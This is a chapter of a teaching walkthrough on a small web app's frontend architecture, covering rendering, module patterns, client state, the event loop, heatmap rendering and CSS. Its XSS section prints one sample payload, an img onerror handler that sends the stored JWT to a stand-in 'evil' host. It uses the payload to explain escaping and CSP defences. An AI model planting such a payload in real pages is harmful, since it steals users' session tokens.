# 02 — Frontend Architecture

Files: `public/index.html`, `public/css/style.css`, `public/js/{api,auth,tasks,heatmap,app}.js`

## 2.1 How a browser turns your files into pixels (the critical rendering path)

Every frontend performance conversation starts here.

```
HTML bytes → tokens → DOM tree
CSS  bytes → tokens → CSSOM tree
DOM + CSSOM → Render tree → Layout (geometry) → Paint (pixels) → Composite (GPU layers)
```

Key facts you must internalise:

- **CSS is render-blocking.** The browser will not paint until CSSOM is built.
  `index.html` loads Google Fonts CSS from a third-party origin *before*
  `style.css` — so first paint waits on a DNS lookup + TLS handshake to
  `fonts.googleapis.com`. The `<link rel=preconnect>` tags on lines 8–9 exist
  exactly to warm that connection early. That's a real optimisation, correctly
  applied.
- **`<script>` without `defer`/`async` is parser-blocking.** Hustle's five
  scripts sit at the *bottom* of `<body>` (lines 133–137), which is the classic
  pre-`defer` trick: by the time the parser reaches them, the DOM above exists.
  Adding `defer` and moving them to `<head>` would let the browser download them
  in parallel with HTML parsing — strictly better.
- **Reflow vs repaint.** Changing `width` = layout (expensive). Changing `color`
  or `opacity`/`transform` = paint/composite (cheap, GPU). The heatmap's
  `animationDelay` staggering (`heatmap.js`) animates ~370 cells; using
  transform/opacity keeps this off the layout path.

**The heatmap is the frontend's heaviest operation:** it creates ~371 DOM nodes
and attaches ~365 click listeners on every refresh, and refresh happens after
*every* task toggle. See §2.6 for how to fix that.

## 2.2 The revealing-module pattern (how this app organises code without a framework)

There is no bundler, no `import`. Instead each file defines one object literal
and hangs it on `window`:

```js
const Tasks = { init() {...}, loadTasks() {...} };
window.Tasks = Tasks;          // tasks.js
```

This is the **namespace/singleton pattern**, the standard pre-2015 way to avoid
polluting global scope with dozens of names. Load order in `index.html` *is* the
dependency graph:

```
api.js  (no deps)
auth.js (needs API, App)
tasks.js(needs API, App, Heatmap)
heatmap.js(needs API)
app.js  (needs all → runs last, owns DOMContentLoaded)
```

Every cross-module call is defensive: `if (window.Heatmap) window.Heatmap.refresh()`.
That guard exists precisely *because* load order is implicit and fragile — a
symptom that this is the pattern's weakness. ES modules (`<script type="module">`
+ `import`) make the graph explicit, give you real private scope, and defer by
default. That's a zero-build-tool upgrade you can do in an afternoon.

**Coupling analysis** (who calls whom):

```
App ──► Auth, Tasks, Heatmap, API
Auth ─► API, App
Tasks ► API, App, Heatmap
Heatmap ► API
```

`Tasks → Heatmap` is the smelly edge: a task module shouldn't know a
visualisation exists. The decoupled version is an **event bus**:

```js
// instead of: if (window.Heatmap) window.Heatmap.refresh();
document.dispatchEvent(new CustomEvent('hustle:data-changed'));
// heatmap.js: document.addEventListener('hustle:data-changed', () => this.refresh());
```

Now Tasks publishes a fact; anyone who cares subscribes. This is the
**pub/sub pattern** — the same idea as Kafka topics, just in one process.

## 2.3 The SPA shell and client-side routing

Hustle is a **Single Page Application** with the simplest possible router: none.
"Routing" is `App.showAuth()` / `App.showDashboard()` toggling `.hidden`/`.active`
classes on two `<section>`s (`app.js` lines 225–241).

The server cooperates via a **catch-all** (`server.js` line 26):

```js
app.get('/{*splat}', (req,res) => res.sendFile('public/index.html'));
```

Why that exists: in an SPA the client owns the URL space. If a user hard-refreshes
`/dashboard`, the server has no such file — without the catch-all they'd get 404.
So the server returns the shell and lets JS decide what to show. (Note the
Express **5** wildcard syntax `{*splat}`; Express 4 used `*`. The installed
version is `^4.19.2`, so this route only works because `^` allowed a v5 install
— worth pinning. See chapter 12, finding #26.)

**Consequences of CSR you should be able to recite:**
- First paint requires HTML + CSS + 5 JS files + an `/api/auth/me` round trip
  before anything meaningful appears. That's the "blank screen" tax.
- SEO: crawlers see an empty shell. Irrelevant for a private tracker; fatal for
  a marketing site.
- Alternatives: SSR (render HTML on the server, hydrate on client), SSG
  (pre-build at deploy), islands/partial hydration. Trade CPU-on-server for
  time-to-first-content.

## 2.4 Client state, and the fact that there isn't any

State in Hustle lives in exactly three places:

1. **The DOM itself** — a task's completed state is the `.completed` class and
   the checkbox's `checked` property.
2. **Module fields** — `Tasks.todayDate`, `Heatmap.currentYear`.
3. **`localStorage`** — the JWT under key `hustle_token`.

There is no single source of truth, so the app must do **optimistic UI with
manual rollback**:

```js
// tasks.js — checkbox handler
catch (err) {
  e.target.checked = !e.target.checked;   // revert the optimistic flip
  window.App.showToast('Failed to update task','error');
}
```

That's exactly what React Query / SWR automate for you. Understanding *why*
frameworks exist is more valuable than using one: they exist to keep a
declarative model (`state → UI`) so you never hand-write a rollback again.

### Web storage primer

| | localStorage | sessionStorage | Cookie |
|---|---|---|---|
| Lifetime | until cleared | until tab closes | `Expires`/`Max-Age` |
| Size | ~5–10 MB | ~5 MB | ~4 KB |
| Sent to server automatically | ❌ | ❌ | ✅ (this causes CSRF) |
| Readable by JS | ✅ (so XSS steals it) | ✅ | ❌ if `HttpOnly` |

Hustle stores the JWT in `localStorage` → **immune to CSRF, vulnerable to XSS**.
Chapter 06 covers the alternative (HttpOnly + SameSite cookie + CSRF token) and
why "it depends" is the honest answer.

Also note: the "MAINTAIN LINK" remember-me checkbox (`index.html` line 36) is
never read by any JS. Dead UI. Real implementation = short-lived access token in
memory + long-lived refresh token, gated on that checkbox.

## 2.5 The event loop, async, and why the UI never freezes

JavaScript is single-threaded but non-blocking. The runtime is:

```
call stack  ──► (empty?) ──► microtask queue (Promises) ──► macrotask queue
                                                             (setTimeout, I/O, events)
                              ↑ drained COMPLETELY between each macrotask
```

Where you can see it in this code:

- `async/await` in every handler → syntactic sugar over promises → each `await`
  yields to the loop, so a slow network call never blocks scrolling.
- `window.requestAnimationFrame` in `Tasks.animateValue` → the score counter
  ticks in sync with the display's refresh (~16.7 ms), never mid-paint.
- `setTimeout(..., msUntilMidnight)` in `App.setupMidnightTimer` → a macrotask
  scheduled up to 24 h out.

**Interview-grade gotcha in this file:** `setupMidnightTimer` computes
`midnight.setHours(24,0,0,0)` and re-arms itself after firing. Two real bugs
hide there — (a) `setTimeout` delays are clamped/unreliable across laptop sleep,
so a machine suspended over midnight fires late; (b) drift accumulates on each
re-arm. Robust version: also re-check on `visibilitychange` and compare the
stored date string:

```js
document.addEventListener('visibilitychange', () => {
  if (!document.hidden && Tasks.todayDate !== Tasks.toLocalDateStr(new Date())) {
    Tasks.bootSequence();
  }
});
```

## 2.6 Rendering the heatmap — an algorithms interlude

`Heatmap.renderHeatmap()` is the most interesting function in the frontend.

```
1. Build a hash map  dataMap[YYYY-MM-DD] → dayLog     ── O(n) build, O(1) lookup
2. Snap gridStart back to the previous Sunday          ── calendar alignment
3. Snap gridEnd forward to the next Saturday
4. Walk day-by-day, emitting one <div> per day into a CSS-grid column flow
5. Emit month labels positioned by gridColumnStart = weekIndex
```

That map-then-scan is a textbook **hash join**: instead of `data.find(...)` for
each of 365 cells (O(n·m) ≈ 133k comparisons) you pay one pass to index and then
O(1) lookups. Same principle as a database's hash join and as memoisation.

Three concrete improvements:

1. **Event delegation.** Replace 365 listeners with one on the container:
   ```js
   grid.addEventListener('click', e => {
     const cell = e.target.closest('.heatmap-cell');
     if (cell) this.openPanel(cell.dataset.date, dataMap[cell.dataset.date]);
   });
   ```
   Uses the **bubbling** phase of DOM event propagation (capture → target →
   bubble). Fewer closures, less memory, works for cells added later.
2. **DocumentFragment / single `innerHTML`.** Appending 371 nodes to a live
   parent risks repeated layout. Build in a `DocumentFragment`, append once.
   (The code already half-does this by building `gridWrapper` detached — good.)
3. **Don't refetch the whole year after every toggle.** Patch the one changed
   cell locally, or add an ETag/`If-None-Match` so the server can answer 304.

### The colour-level rule (a product bug hiding in a render function)

```js
} else if (dayData && dayData.nextDayPlanned) {     // ← gate
    if (dayData.score <= 0) level = 1; ... else level = 4;
} else {
    cell.className = 'heatmap-cell level-0';
}
```

A day where you completed 6 tasks (+30) but forgot to press "LOCK IN BRIEFING"
renders as **completely inactive**. Score and planning are two orthogonal facts
being squeezed into one visual channel. Fix: colour intensity = score, and show
"planned" as a corner dot/ring. See chapter 13 add-on #3.

## 2.7 XSS and DOM injection in the frontend

`Tasks.escapeHtml()` escapes `& < > " '` before interpolating task text into
`innerHTML` — correct, and the single most important line of frontend security
in the app. Without it, a task named
`<img src=x onerror="fetch('//evil/?t='+localStorage.hustle_token)">` would
exfiltrate your JWT.

But the pattern is fragile: safety depends on every future `innerHTML` author
remembering. Two structural fixes:

```js
// 1. Use textContent — impossible to inject
const span = document.createElement('span');
span.className = 'task-text';
span.textContent = task.text;

// 2. Add a Content-Security-Policy header so inline handlers can't run at all
//    Content-Security-Policy: default-src 'self'; script-src 'self'
```

Note `Heatmap.openPanel` also builds HTML with `innerHTML`, but only interpolates
numbers and a server-formatted date — safe today, one refactor away from not
being. Chapter 07 expands.

## 2.8 CSS architecture

`style.css` is 715 lines of hand-written CSS using:

- **Custom properties** (`var(--accent-green)`) — runtime-themeable design
  tokens. This is what makes add-on #1 (light/dark themes) a 20-line change.
- **CSS Grid** for the heatmap (`grid-auto-flow: column` gives you the
  week-per-column layout for free) and the dashboard.
- **Glassmorphism** (`backdrop-filter: blur()`) — beautiful, but it forces a new
  compositing layer and is genuinely expensive on low-end phones.

Missing: no responsive strategy audit, no `prefers-reduced-motion` guard (the
371 staggered cell animations are a vestibular-trigger), no focus-visible styles
for keyboard users. Accessibility is discussed in add-on #12.

## 2.9 Level-up path for the frontend

| Stage | Change | Why |
|---|---|---|
| 1 | `type="module"` + real imports | explicit deps, private scope, defer-by-default |
| 2 | Event delegation + fragment rendering | O(1) listeners, fewer reflows |
| 3 | A tiny store (`state → render()`) | one source of truth, kill manual rollback |
| 4 | Service Worker + cache-first shell | offline-capable PWA (add-on #6) |
| 5 | Vite build: bundle, minify, hash filenames | 1 request, far-future caching |
| 6 | Framework (React/Svelte) only if the UI grows | virtual DOM/compiler pays off past ~5 screens |

---
**Prev:** [01 — Architecture](01-architecture-overview.md) · **Next:** [03 — Backend](03-backend.md)
